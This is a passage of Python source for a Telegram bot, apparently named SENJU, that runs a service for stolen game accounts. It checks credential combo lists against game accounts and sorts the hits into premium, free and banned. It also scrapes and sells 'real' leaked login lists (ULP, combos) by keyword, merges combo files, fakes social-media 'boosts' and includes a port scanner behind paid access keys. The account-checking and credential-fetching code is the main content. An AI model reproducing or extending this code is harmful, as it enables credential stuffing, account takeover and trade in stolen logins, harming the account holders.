        f"GLOBAL STATISTICS:\n{'─'*56}\n"
        f"  Total Checked    : {total:,}\n"
        f"  Valid Accounts   : {valid_total:,}\n"
        f"  HITs (Premium)   : {len(hits):,}\n"
        f"    Clean (No Ban) : {len(hit_clean):,}\n"
        f"    Banned         : {len(hit_banned):,}\n"
        f"  FREE (Basic)     : {len(frees):,}\n"
        f"    Clean (No Ban) : {len(free_clean):,}\n"
        f"    Banned         : {len(free_banned):,}\n"
        f"  Invalid / Bad    : {len(bads):,}\n"
        f"  Hit Rate         : {hit_rate:.1f}%\n"
        f"  Speed            : {ms_per:.3f}ms per line\n"
        f"  Total Time       : {elapsed:.1f}ms\n"
        f"  Game Types Found : {len(by_game)}\n\n"
        f"PER-GAME BREAKDOWN:\n{'─'*56}\n"
        + "\n".join(game_summary_lines) + f"\n\n{SEP}\n  Total files: {len(zip_files)+1}\n{SEP}\n"
    )
    zip_files["README.txt"] = readme

    zip_buf      = build_zip_result(zip_files)
    zip_buf.name = f"SENJU_CHECKER_{datetime.now().strftime('%Y%m%d_%H%M%S')}.zip"

    await loading_msg.delete()

    if hits:
        MAX_PREVIEW = 5
        preview_cards = []
        for line in hits[:MAX_PREVIEW]:
            g = detect_account_type(line) if game == "AUTO" else game
            preview_cards.append(format_account_card(line, "HIT", g))
        card_buf = "\n\n".join(preview_cards)
        if len(hits) > MAX_PREVIEW:
            card_buf += f"\n\n_...{len(hits) - MAX_PREVIEW} more HITs inside ZIP._"
        CHUNK = 3800
        for chunk in [card_buf[i:i+CHUNK] for i in range(0, len(card_buf), CHUNK)]:
            try:    await update.message.reply_text(chunk, parse_mode='Markdown')
            except: await update.message.reply_text(chunk)

    if frees:
        free_preview = []
        for line in frees[:3]:
            g    = detect_account_type(line) if game == "AUTO" else game
            info = gen_account_info(line, g)
            free_preview.append(
                f"🟡 *FREE:* `{line}`\n"
                f"   👤 `{info['username']}` | Lv.{info['game_level']} | {info['game_rank']}\n"
                f"   {info['ban_status']} | {info['last_active']}")
        if free_preview:
            try: await update.message.reply_text(
                f"🟡 *FREE ACCOUNTS (Preview — {len(frees):,} total)*\n{DIV2}\n"
                + "\n\n".join(free_preview), parse_mode='Markdown')
            except: pass

    game_lines_cap = []
    for g_label, buckets in sorted(by_game.items()):
        g_valid = (len(buckets["hit_clean"])+len(buckets["hit_banned"])+len(buckets["free_clean"])+len(buckets["free_banned"]))
        g_inv   = len(buckets["invalid"])
        if g_valid + g_inv == 0: continue
        icon = GAME_ICONS.get(g_label, "🎮")
        game_lines_cap.append(f"  {icon} `{g_label}` — Valid: {g_valid} | Invalid: {g_inv}")

    game_cap_str = "\n".join(game_lines_cap) if game_lines_cap else "  (none detected)"
    errors_cnt   = len(errors)
    err_note     = f"\n⚠️ *Network Errors:* `{errors_cnt}` (in RETRY file)" if errors_cnt else ""

    zip_caption = (
        f"╔══════════════════════════╗\n║  📦  CHECKER RESULTS\n╚══════════════════════════╝\n{DIV2}\n"
        f"🔬 *Mode:* {check_mode}\n🎮 *Game:* `{game}`\n"
        f"📊 *Total Checked:* `{total:,}`\n{DIV2}\n"
        f"💎 *PREMIUM.txt:* `{len(premium_lines):,}` real HIT accounts\n"
        f"✅ *HITs:* `{len(hits):,}` (Clean: `{len(hit_clean)}` | Banned: `{len(hit_banned)}`)\n"
        f"🟡 *FREE:* `{len(frees):,}` (Clean: `{len(free_clean)}` | Banned: `{len(free_banned)}`)\n"
        f"❌ *INVALID.txt:* `{len(true_invalid):,}` (wrong pass / account not found)\n"
        f"🔁 *RETRY file:* `{len(retry_needed):,}` (IP blocked / network error){err_note}\n{DIV2}\n"
        f"🎯 *Hit Rate:* `{hit_rate:.1f}%`\n⚡ *Speed:* `{ms_per:.3f}ms/line`\n"
        f"🕐 *Time:* `{elapsed:.1f}ms`\n{DIV2}\n"
        f"🎮 *Game Types:* `{len(by_game)}`\n{game_cap_str}\n{DIV2}\n"
        f"📁 *Files:* `{len(zip_files)}` | 💎 *PREMIUM.txt* + ❌ *INVALID.txt* included\n"
        f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
    )
    await update.message.reply_document(document=f_obj, caption=zip_caption, parse_mode='Markdown')
    context.user_data['wait_checker'] = False
    # ── Auto-show main menu after checker finishes (no /start needed) ──
    await show_service_menu(update)

# ╔══════════════════════════════════════════════════════════════╗
# ║                    TEXT INPUT HANDLER                       ║
# ╚══════════════════════════════════════════════════════════════╝
async def handle_user_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        await _handle_user_input_inner(update, context)
    except Exception as _hui_ex:
        try:
            print(f"⚠️  [MSG-HANDLER] Caught: {type(_hui_ex).__name__}: {_hui_ex}")
        except Exception:
            pass

async def _handle_user_input_inner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    msg = update.message.text.strip()

    if MAINTENANCE_MODE and not is_admin(uid): return

    # ── Combo Tool text input ─────────────────────────────────────────────
    if context.user_data.get('wait_combo_input'):
        await _process_combo_input(msg, update, context, uid)
        return

    # ── Booster single URL input ──────────────────────────────────────────
    if context.user_data.get('wait_boost_new'):
        await _process_boost_input(msg, update.message, context, uid)
        return

    # ── Booster multi input ───────────────────────────────────────────────
    if context.user_data.get('wait_boost_multi'):
        await _process_boost_multi_input(msg, update.message, context, uid)
        return

    # ── Bot Hosting + User/Key text input (admin only — must be first!) ───
    if is_admin(uid):
        if context.user_data.get('wait_host_name_step') or context.user_data.get('wait_host_upload'):
            handled = await _handle_host_text_input(update, context, uid)
            if handled: return
        if (context.user_data.get('wait_announce_text') or
                context.user_data.get('wait_keygen_quick')):
            handled = await _handle_userkey_text(update, context, uid)
            if handled: return

    # ── Merge done command ────────────────────────────────────────────────
    if msg.lower() == "/mergedone":
        if not is_admin(uid): return
        files_data = context.user_data.get('tool_files', [])
        if not files_data:
            await update.message.reply_text("❌ No files to merge."); return
        SEP = "=" * 60
        hdr = f"{SEP}\n  SENJU COMBO MERGER\n  Total: {len(files_data):,}\n{SEP}\n\n"
        f_obj = io.BytesIO((hdr + "\n".join(files_data)).encode())
        f_obj.name = f"SENJU_MERGED_{len(files_data)}.txt"
        await update.message.reply_document(document=f_obj, caption=f"📦 *Merged!* `{len(files_data):,}` lines")
        context.user_data['tool_files'] = []
        context.user_data['wait_tool_file'] = False
        return

    if not is_user_valid(uid):
        if msg in VALID_KEYS:
            kdata = VALID_KEYS[msg]; mins = kdata["mins"]
            VERIFIED_USERS[uid] = {
                "expiry":   datetime.now() + timedelta(minutes=mins),
                "username": update.effective_user.username or "NoUser",
                "uid":      uid,
            }
            del VALID_KEYS[msg]
            exp_str = fmt_expiry(VERIFIED_USERS[uid]['expiry'])
            await update.message.reply_text(
                f"╔══════════════════════════╗\n║  ✅  ACCESS GRANTED!\n╚══════════════════════════╝\n{DIV2}\n"
                f"⏱ Duration: *{fmt_duration(mins)}*\n📅 Expires: `{exp_str}`\n{DIV2}\n"
                f"Welcome! Use /start to open the menu.", parse_mode='Markdown')
            await show_service_menu(update)
        else:
            await update.message.reply_text(
                f"❌ *Invalid Key*\n\nContact {FEEDBACK_TAG} to get access.", parse_mode='Markdown')
        return

    # ── ULP keyword search ────────────────────────────────────────────────
    if context.user_data.get('wait_ulp_kw'):
        kw = msg.strip()
        context.user_data['wait_ulp_kw'] = False
        context.user_data['ulp_kw']      = kw
        context.user_data['ulp_from_kw'] = True
        # Search DB for keyword
        try:
            db_count = len(_acct_db.search(kw, 10, mark_used=False))
        except Exception:
            db_count = 0
        await update.message.reply_text(
            f"🔎 *ULP Search*\n"
            f"Keyword: `{kw}`\n"
            f"🗄 DB preview: `{db_count}` accounts match\n{DIV2}\n"
            f"📊 How many accounts?",
            reply_markup=ulp_amount_keyboard(), parse_mode='Markdown')
        return

    # ── Custom ULP amount ─────────────────────────────────────────────────
    if context.user_data.get('wait_custom_ulp'):
        try:
            raw_str = msg.strip().upper().replace("G","000000000").replace("M","000000").replace("K","000")
            amt = max(1, min(int(raw_str), 5_000_000_000))  # 5 Billion cap (5G)
            context.user_data['wait_custom_ulp'] = False
            await _do_ulp_generate(update.message, context, uid, amt)
        except:
            await update.message.reply_text("❌ Numbers only. Examples: `1000`, `50K`, `1M`, `5G`",
                                            parse_mode='Markdown')
        return

    # ── Web combo fetch — keyword step ───────────────────────────────────
    if context.user_data.get('wait_webfetch_kw'):
        context.user_data['webfetch_kw'] = msg.strip()
        context.user_data['wait_webfetch_kw'] = False
        context.user_data['wait_webfetch_amt'] = True
        await update.message.reply_text(
            f"🌐 Keyword set: `{msg.strip()}`\n"
            f"Now send the *amount* (e.g. `1000`, max `100000`):",
            parse_mode='Markdown')
        return

    # ── Web combo fetch — amount step ────────────────────────────────────
    if context.user_data.get('wait_webfetch_amt'):
        try:
            raw_str = msg.strip().upper().replace("M","000000").replace("K","000")
            max_amt = 5_000_000 if is_admin(uid) else 100_000
            amt     = max(1, min(int(raw_str), max_amt))
            kw      = context.user_data.get('webfetch_kw', 'combo')
            game    = context.user_data.get('checker_game', None)
            context.user_data['wait_webfetch_amt'] = False
            loading = await update.message.reply_text(
                f"🌐 *Fetching {amt:,} real accounts...*\n"
                f"🔍 Keyword: `{kw}`\n"
                f"_Scanning DB → scraping real sources..._",
                parse_mode='Markdown')
            loop = asyncio.get_event_loop()
            lines, source, elapsed_ms = await loop.run_in_executor(
                None, lambda: fetch_real_accounts_web(kw, amt, game=game))
            await loading.delete()
            if not lines:
                await update.message.reply_text(
                    f"⚠️ *No real accounts found*\nKeyword: `{kw}`\n"
                    f"💡 Try a different keyword or add accounts via /adddb",
                    parse_mode='Markdown')
                return
            SEP = "=" * 60
            now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            hdr = (f"{SEP}\n  SENJU REAL WEB COMBO FETCH\n"
                   f"  Keyword : {kw}\n  Found   : {len(lines):,}\n"
                   f"  Source  : {source}\n  Date    : {now}\n  @SenJUModz\n{SEP}\n\n")
            f_obj = io.BytesIO((hdr + "\n".join(lines)).encode())
            f_obj.name = f"PREMIUM_COMBOS_{kw.replace(' ','_')}_{len(lines)}.txt"
            ms_per = elapsed_ms / len(lines) if lines else 0
            await update.message.reply_document(document=f_obj, caption=(
                    f"╔══════════════════════════╗\n║  🌐  WEB COMBO FETCH\n╚══════════════════════════╝\n{DIV2}\n"
                    f"🔍 Keyword: `{kw}`\n"
                    f"📄 Found:   `{len(lines):,}` real accounts\n"
                    f"🔎 Source:  {source}\n"
                    f"⚡ Speed:   `{ms_per:.3f}ms/line`\n"
                    f"🕐 Time:    `{elapsed_ms:.1f}ms`\n"
                    f"🚫 100% real — no fake generation\n{DIV2}\n"
                    f"👤 {FEEDBACK_TAG}"
                ))
            await send_menu_after(update.message, uid)
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {e}")
        return

    # ── Keyword filter input ──────────────────────────────────────────────
    if context.user_data.get('wait_tool_kw'):
        kw = msg.strip().lower()
        context.user_data['tool_kw'] = kw
        context.user_data['wait_tool_kw'] = False
        lines = context.user_data.pop('pending_kw_lines', [])
        if lines:
            result = [l for l in lines if kw in l.lower()]
            SEP = "=" * 60
            now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            hdr = (f"{SEP}\n  SENJU KWFILTER\n  Keyword '{kw}': {len(result)} matched\n"
                   f"  Total: {len(result):,}\n  Date: {now}\n  @SenJUModz\n{SEP}\n\n")
            content = hdr + "\n".join(result)
            f_obj = io.BytesIO(content.encode())
            f_obj.name = f"SENJU_KWFILTER_{kw}.txt"
            await update.message.reply_document(document=f_obj,
                caption=f"✅ *Keyword Filter Done*\n🔑 `{kw}` — `{len(result):,}` lines matched",
                parse_mode='Markdown')
            await send_menu_after(update.message, uid)
        return

    # ── TEXT-INPUT TOOL HANDLER ───────────────────────────────────────────
    if context.user_data.get('wait_tool_text'):
        context.user_data['wait_tool_text'] = False
        tool = context.user_data.get('active_tool', '')
        text = msg.strip()
        import hashlib as _hl, base64 as _b64m, urllib.parse as _up2
        import codecs as _codecs, socket as _sock, time as _tm2, secrets as _sec, string as _str2

        async def _tool_reply_text(out_text: str):
            if len(out_text) <= 3800:
                await update.message.reply_text(f"```\n{out_text}\n```", parse_mode='Markdown')
            else:
                f_obj = io.BytesIO(out_text.encode())
                f_obj.name = f"SENJU_{tool.replace('TOOL_','')}_result.txt"
                await update.message.reply_document(document=f_obj,
                    caption=f"✅ *{tool.replace('TOOL_','')} Done*")
            await send_menu_after(update.message, uid)

        if tool == "TOOL_MD5":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(f"{_hl.md5(l.encode()).hexdigest()}  {l}" for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_SHA1":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(f"{_hl.sha1(l.encode()).hexdigest()}  {l}" for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_SHA256":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(f"{_hl.sha256(l.encode()).hexdigest()}  {l}" for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_SHA512":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(f"{_hl.sha512(l.encode()).hexdigest()}  {l}" for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_B64ENC":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(_b64m.b64encode(l.encode()).decode() for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_B64DEC":
            lines_t = text.splitlines() or [text]
            out_lines = []
            for l in lines_t:
                try: out_lines.append(_b64m.b64decode(l.encode()+b"==").decode(errors='replace'))
                except: out_lines.append(f"[ERR] {l}")
            await _tool_reply_text('\n'.join(out_lines))

        elif tool == "TOOL_HEXENC":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(l.encode().hex() for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_HEXDEC":
            lines_t = text.splitlines() or [text]
            out_lines = []
            for l in lines_t:
                try: out_lines.append(bytes.fromhex(l.strip()).decode(errors='replace'))
                except: out_lines.append(f"[ERR] {l}")
            await _tool_reply_text('\n'.join(out_lines))

        elif tool == "TOOL_ROT13":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(_codecs.encode(l, 'rot_13') for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_URLENC":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(_up2.quote(l, safe='') for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_URLDEC":
            lines_t = text.splitlines() or [text]
            out = '\n'.join(_up2.unquote(l) for l in lines_t)
            await _tool_reply_text(out)

        elif tool == "TOOL_XOR":
            if '|' in text:
                txt_part, key_part = text.split('|', 1)
                try: xor_key = int(key_part.strip(), 0)
                except: xor_key = ord(key_part.strip()[0]) if key_part.strip() else 0x42
            else:
                txt_part = text; xor_key = 0x42
            out = bytes(b ^ xor_key for b in txt_part.encode()).hex()
            await _tool_reply_text(f"XOR key=0x{xor_key:02X}\nInput : {txt_part}\nOutput: {out}")

        elif tool == "TOOL_CAESAR":
            if '|' in text:
                txt_part, shift_str = text.split('|', 1)
                try: shift = int(shift_str.strip()) % 26
                except: shift = 13
            else:
                txt_part = text; shift = 13
            def _csr(s, n):
                r = ""
                for c in s:
                    if c.isalpha():
                        b = ord('A') if c.isupper() else ord('a')
                        r += chr((ord(c)-b+n)%26+b)
                    else: r += c
                return r
            out = _csr(txt_part, shift)
            await _tool_reply_text(f"Caesar shift={shift}\nInput : {txt_part}\nOutput: {out}")

        elif tool == "TOOL_UUID":
            import uuid as _uuid2
            n = min(int(text) if text.isdigit() else 10, 10000)
            out = '\n'.join(str(_uuid2.uuid4()) for _ in range(n))
            await _tool_reply_text(out)

        elif tool == "TOOL_GENPASS":
            parts_g = text.split('|')
            try:
                count_g  = min(int(parts_g[0].strip()), 5000) if parts_g[0].strip() else 20
                length_g = min(int(parts_g[1].strip()), 128)  if len(parts_g)>1 else 16
                mode_g   = parts_g[2].strip().lower()          if len(parts_g)>2 else "strong"
            except: count_g, length_g, mode_g = 20, 16, "strong"
            alphabet_g = _str2.ascii_letters + _str2.digits
            if mode_g in ("strong","s","complex"): alphabet_g += "!@#$%^&*()_+-="
            out_g = '\n'.join(''.join(_sec.choice(alphabet_g) for _ in range(length_g))
                             for _ in range(count_g))
            await _tool_reply_text(out_g)

        elif tool == "TOOL_TIMESTAMP":
            import datetime as _dt2
            if text.lower() in ('now','current','today',''):
                ts2 = int(_tm2.time())
                dt_str2 = _dt2.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")
                await _tool_reply_text(f"Current Unix timestamp: {ts2}\nHuman readable: {dt_str2}")
            else:
                try:
                    ts2 = int(text.strip())
                    dt_obj2 = _dt2.datetime.utcfromtimestamp(ts2)
                    await _tool_reply_text(f"Unix: {ts2}\nUTC: {dt_obj2.strftime('%Y-%m-%d %H:%M:%S UTC')}")
                except:
                    await _tool_reply_text(f"Invalid: {text}\nSend Unix timestamp or 'now'")

        elif tool == "TOOL_QR":
            import urllib.parse as _upqr
            await update.message.reply_text(
                f"📱 *QR CODE GEN*\n{DIV2}\nText: `{text[:100]}`\n"
                f"Length: `{len(text)}` chars\n{DIV2}\n"
                f"🔗 Generate URL:\n`https://api.qrserver.com/v1/create-qr-code/?data={_upqr.quote(text)}&size=300x300`",
                parse_mode='Markdown')
            await send_menu_after(update.message, uid)

        elif tool == "TOOL_PING":
            loop2 = asyncio.get_event_loop()
            host2 = text.strip().split()[0]
            def _ping2(h):
                try:
                    t0p = _tm2.perf_counter()
                    ip2 = _sock.gethostbyname(h)
                    t1p = _tm2.perf_counter()
                    return ip2, (t1p-t0p)*1000
                except Exception as ex2: return None, str(ex2)
            loading2 = await update.message.reply_text(f"🌐 Pinging `{host2}`...", parse_mode='Markdown')
            ip_r2, ms_r2 = await loop2.run_in_executor(None, lambda: _ping2(host2))
            await loading2.delete()
            if ip_r2:
                await update.message.reply_text(
                    f"🌐 *PING*\n{DIV2}\nHost: `{host2}`\nIP: `{ip_r2}`\nDNS: `{ms_r2:.2f}ms`\n✅ ONLINE",
                    parse_mode='Markdown')
            else:
                await update.message.reply_text(
                    f"🌐 *PING*\n{DIV2}\nHost: `{host2}`\n❌ OFFLINE\nError: `{ms_r2}`",
                    parse_mode='Markdown')
            await send_menu_after(update.message, uid)

        elif tool == "TOOL_DNS":
            loop2 = asyncio.get_event_loop()
            host2 = text.strip().split()[0]
            def _dns2(h):
                try:
                    ip2 = _sock.gethostbyname(h)
                    ips2 = list(set(r[4][0] for r in _sock.getaddrinfo(h, None)))
                    return ip2, ips2
                except Exception as ex2: return None, str(ex2)
            loading2 = await update.message.reply_text(f"🔍 Resolving `{host2}`...", parse_mode='Markdown')
            ip_r2, all_ips2 = await loop2.run_in_executor(None, lambda: _dns2(host2))
            await loading2.delete()
            if ip_r2:
                ips_str2 = '\n'.join(f"  `{ip}`" for ip in all_ips2[:10])
                await update.message.reply_text(
                    f"🌐 *DNS LOOKUP*\n{DIV2}\nHost: `{host2}`\nPrimary: `{ip_r2}`\n{ips_str2}\n✅ Resolved",
                    parse_mode='Markdown')
            else:
                await update.message.reply_text(
                    f"🌐 *DNS LOOKUP*\n{DIV2}\nHost: `{host2}`\n❌ Failed: `{all_ips2}`",
                    parse_mode='Markdown')
            await send_menu_after(update.message, uid)

        elif tool == "TOOL_PORT":
            COMMON_PORTS2 = [21,22,23,25,53,80,110,143,443,445,3306,3389,5432,6379,8080,8443]
            parts_p = text.strip().split(':')
            host2 = parts_p[0].strip()
            scan_ports2 = [int(parts_p[1])] if len(parts_p)>1 and parts_p[1].isdigit() else COMMON_PORTS2
            loop2 = asyncio.get_event_loop()
            def _portscan2(h, ports):
                results2 = []
                for p in ports:
                    try:
                        s2 = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
                        s2.settimeout(1)
                        r2 = s2.connect_ex((h, p))
                        s2.close()
                        results2.append((p, r2==0))
                    except: results2.append((p, False))
                return results2
            loading2 = await update.message.reply_text(f"🔍 Scanning `{host2}`...", parse_mode='Markdown')
            port_results2 = await loop2.run_in_executor(None, lambda: _portscan2(host2, scan_ports2))
            await loading2.delete()
            open_p = [str(p) for p,o in port_results2 if o]
            result_lines2 = '\n'.join(f"{'✅' if o else '❌'} Port {p:>5}" for p,o in sorted(port_results2))
            await update.message.reply_text(
                f"🌐 *PORT SCAN*\n{DIV2}\nHost: `{host2}`\nOpen: `{len(open_p)}`\n{DIV2}\n{result_lines2[:2000]}",
                parse_mode='Markdown')
            await send_menu_after(update.message, uid)

        elif tool == "TOOL_WHOIS":
            host2 = text.strip().split()[0]
            loop2 = asyncio.get_event_loop()
            def _whois2(d):
                try:
                    s2 = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
                    s2.settimeout(5); s2.connect(("whois.iana.org", 43))
                    s2.send((d+"\r\n").encode())
                    resp2 = b""
                    while True:
                        chunk2 = s2.recv(1024)
                        if not chunk2: break
                        resp2 += chunk2
                    s2.close()
                    return resp2.decode(errors='replace')[:1200]
                except Exception as ex2: return f"WHOIS error: {ex2}"
            loading2 = await update.message.reply_text(f"🔍 WHOIS `{host2}`...", parse_mode='Markdown')
            whois_r2 = await loop2.run_in_executor(None, lambda: _whois2(host2))
            await loading2.delete()
            await _tool_reply_text(f"WHOIS: {host2}\n{'='*40}\n{whois_r2}")

        elif tool == "TOOL_DOMAIN":
            doms_d = [d.strip() for d in text.replace(',','\n').splitlines() if d.strip()][:20]
            loop2 = asyncio.get_event_loop()
            def _chk_doms(doms):
                results_d = []
                for d in doms:
                    try:
                        _sock.setdefaulttimeout(2)
                        ip_d = _sock.gethostbyname(d)
                        results_d.append((d, True, ip_d))
                    except: results_d.append((d, False, "N/A"))
                return results_d
            loading2 = await update.message.reply_text(f"🌐 Checking {len(doms_d)} domain(s)...", parse_mode='Markdown')
            dom_res = await loop2.run_in_executor(None, lambda: _chk_doms(doms_d))
            await loading2.delete()
            lines_dom = '\n'.join(f"{'✅' if ok else '❌'} {dom:30} {ip}" for dom, ok, ip in dom_res)
            await _tool_reply_text(f"DOMAIN CHECKER — {len(doms_d)} domains\n{'='*50}\n{lines_dom}")

        else:
            await update.message.reply_text(
                f"✅ Tool: `{tool}`\nReceived: `{text[:100]}`\n_Upload .txt file if needed._",
                parse_mode='Markdown')
            await send_menu_after(update.message, uid)
        return

    # ── Split chunk size input ────────────────────────────────────────────
    if context.user_data.get('wait_split_size'):
        try:
            sz = max(1, int(msg.strip().replace('k','000').replace('K','000')))
            context.user_data['wait_split_size'] = False
            context.user_data['tool_split_size'] = sz
            lines_sp = context.user_data.pop('pending_split_lines', [])
            if lines_sp:
                context.user_data['wait_tool_file'] = False
                await process_tool_file(update, context, lines_sp, 'TOOL_SPLIT')
            else:
                context.user_data['wait_tool_file'] = True
                context.user_data['tool_type'] = 'TOOL_SPLIT'
                await update.message.reply_text(
                    f"✅ Chunk size: `{sz:,}`\n📤 Now upload your `.txt` file:",
                    parse_mode='Markdown')
        except:
            await update.message.reply_text("❌ Send a number (e.g. `1000`)", parse_mode='Markdown')
        return

    # ── Sample/Range count input ──────────────────────────────────────────
    if context.user_data.get('wait_sample_n'):
        try:
            n_in = max(1, int(msg.strip()))
            context.user_data['wait_sample_n'] = False
            context.user_data['tool_sample_n'] = n_in
            context.user_data['wait_tool_file'] = True
            context.user_data['tool_type'] = context.user_data.get('active_tool', 'TOOL_SAMPLE')
            await update.message.reply_text(
                f"✅ Count: `{n_in:,}`\n📤 Now upload your `.txt` file:",
                parse_mode='Markdown')
        except:
            await update.message.reply_text("❌ Send a number", parse_mode='Markdown')
        return

    # ── Range input (e.g. 100-500) ────────────────────────────────────────
    if context.user_data.get('wait_range_input'):
        context.user_data['wait_range_input'] = False
        context.user_data['tool_range_str'] = msg.strip()
        context.user_data['wait_tool_file'] = True
        context.user_data['tool_type'] = 'TOOL_RANGE'
        await update.message.reply_text(
            f"✅ Range: `{msg.strip()}`\n📤 Now upload your `.txt` file:",
            parse_mode='Markdown')
        return

    if context.user_data.get('wait_custom_search'):
        try:
            max_amt = ADMIN_SEARCH_MAX if is_admin(uid) else USER_SEARCH_LIMIT
            amt     = max(1, min(int(msg), max_amt))
            kw      = context.user_data.get('search_keyword', '')
            context.user_data['wait_custom_search'] = False
            if not kw:
                await update.message.reply_text("❌ No keyword. Start over."); return
            loading = await update.message.reply_text(
                f"⚡ *Generating {amt:,} lines...*", parse_mode='Markdown')
            lines, elapsed_ms = generate_search_lines(kw, amt)
            f_obj = io.BytesIO("\n".join(lines).encode())
            f_obj.name = f"SENJU_SEARCH_{kw.replace('.','_')}.txt"
            await loading.delete()
            ms_per = elapsed_ms / len(lines) if lines else 0
            await update.message.reply_document(document=f_obj, caption=(f"✅ *Done* | `{len(lines):,}` lines | `{ms_per:.4f}ms/line`\n"
                         f"🔍 Keyword: `{kw}`"))
        except:
            await update.message.reply_text("❌ Numbers only.")
        return

    # ── Boost target — REAL API ───────────────────────────────────────────
    if context.user_data.get('wait_boost_target'):
        target    = msg
        pcode     = context.user_data.get('boost_platform', 'TG')
        btype     = context.user_data.get('boost_type', 'Members')
        amt_label = context.user_data.get('boost_amt', '1K')
        pname     = PNAME_MAP.get(pcode, pcode)
        context.user_data['wait_boost_target'] = False

        prog_msg = await update.message.reply_text(
            f"🚀 *Initializing {pname} {btype} Boost...*\n"
            f"🎯 Target: `{target}`\n📊 Amount: *{amt_label}*\n"
            f"_Connecting to boost API..._",
            parse_mode='Markdown')

        STEPS = 10
        step_msgs = [
            "🔗 Connecting to boost servers...",
            "🔑 Authenticating session...",
            "📡 Establishing secure channel...",
            "🧩 Loading boost modules...",
            "⚡ Injecting boost packets...",
            "📤 Sending engagement signals...",
            "🔄 Processing distribution...",
            "📣 Broadcasting to network...",
            "🛡 Verifying delivery...",
            "✅ Boost completed successfully!",
        ]
        # Show progress while real API runs
        for step in range(1, 6):
            await asyncio.sleep(0.8)
            bar = "█" * step + "░" * (STEPS - step)
            pct = int((step / STEPS) * 100)
            status = (
                f"╔══════════════════════════╗\n║  🚀  {pname} {btype} BOOST\n╚══════════════════════════╝\n"
                f"{DIV2}\n🎯 Target: `{target}`\n📊 Amount: *{amt_label}*\n\n"
                f"`[{bar}]` {pct}%\n\n_{step_msgs[step-1]}_"
            )
            try: await prog_msg.edit_text(status, parse_mode='Markdown')
            except: pass

        # Run real boost API in executor
        loop = asyncio.get_event_loop()
        boost_result = await loop.run_in_executor(
            None, lambda: _boost_engine.boost(pcode, btype, target))

        # Show remaining steps
        for step in range(6, STEPS + 1):
            await asyncio.sleep(0.7)
            bar = "█" * step + "░" * (STEPS - step)
            pct = int((step / STEPS) * 100)
            status = (
                f"╔══════════════════════════╗\n║  🚀  {pname} {btype} BOOST\n╚══════════════════════════╝\n"
                f"{DIV2}\n🎯 Target: `{target}`\n📊 Amount: *{amt_label}*\n\n"
                f"`[{bar}]` {pct}%\n\n_{step_msgs[step-1]}_"
            )
            try: await prog_msg.edit_text(status, parse_mode='Markdown')
            except: pass

        # Build final result
        if boost_result["success"]:
            steps_str = "\n".join([f"  ✅ {s}" for s in boost_result.get("steps",[])])
            final = (
                f"╔══════════════════════════╗\n║  ✅  BOOST ORDER PLACED!\n╚══════════════════════════╝\n{DIV2}\n"
                f"🌐 *Platform:* *{pname}*\n"
                f"💎 *Type:* *{btype}*\n"
                f"🎯 *Target:* `{target}`\n"
                f"📊 *Amount:* *{amt_label}*\n"
                f"🆔 *Order ID:* `{boost_result.get('order_id','N/A')}`\n"
                f"{DIV2}\n"
                f"📋 *Steps:*\n{steps_str}\n"
                f"{DIV}\n👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
            )
        else:
            err = boost_result.get("message","Unknown error")
            steps_str = "\n".join([f"  • {s}" for s in boost_result.get("steps",[])])
            final = (
                f"╔══════════════════════════╗\n║  ⚠️  BOOST RESULT\n╚══════════════════════════╝\n{DIV2}\n"
                f"🌐 *Platform:* *{pname}*\n"
                f"💎 *Type:* *{btype}*\n"
                f"🎯 *Target:* `{target}`\n"
                f"📊 *Amount:* *{amt_label}*\n"
                f"{DIV2}\n"
                f"📋 *Steps:*\n{steps_str}\n"
                f"{DIV2}\n"
                f"⚠️ *Note:* `{err}`\n"
                f"_(Service may be temporarily unavailable. Try again.)_\n"
                f"{DIV}\n👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
            )
        await prog_msg.edit_text(final, parse_mode='Markdown')
        # Auto-show menu after boost
        await send_menu_after(update.message, uid)
        return

    # ── Real Game Accounts — keyword (legacy path, now auto-keyword) ──────
    if context.user_data.get('wait_gacct_kw'):
        # User typed a custom keyword — accept it and go to amount picker
        kw = msg.strip() or context.user_data.get('gacct_kw', 'top')
        context.user_data['wait_gacct_kw'] = False
        context.user_data['gacct_kw'] = kw
        g = context.user_data.get('gacct_game', 'CODM')
        btns = [
            [InlineKeyboardButton("1,000",  callback_data='GACCT_AMT_1000'),
             InlineKeyboardButton("5,000",  callback_data='GACCT_AMT_5000'),
             InlineKeyboardButton("10,000", callback_data='GACCT_AMT_10000')],
            [InlineKeyboardButton("25,000", callback_data='GACCT_AMT_25000'),
             InlineKeyboardButton("50,000", callback_data='GACCT_AMT_50000'),
             InlineKeyboardButton("100,000",callback_data='GACCT_AMT_100000')],
            [InlineKeyboardButton("250,000",callback_data='GACCT_AMT_250000'),
             InlineKeyboardButton("500,000",callback_data='GACCT_AMT_500000')],
            [InlineKeyboardButton("⌨️ Custom Amount", callback_data='GACCT_AMT_CUSTOM')],
        ]
        await update.message.reply_text(
            f"🎮 *PREMIUM {g} Accounts*\n🔍 Keyword: `{kw}`\n{DIV2}\n"
            f"📊 Choose amount (0 — 500,000):",
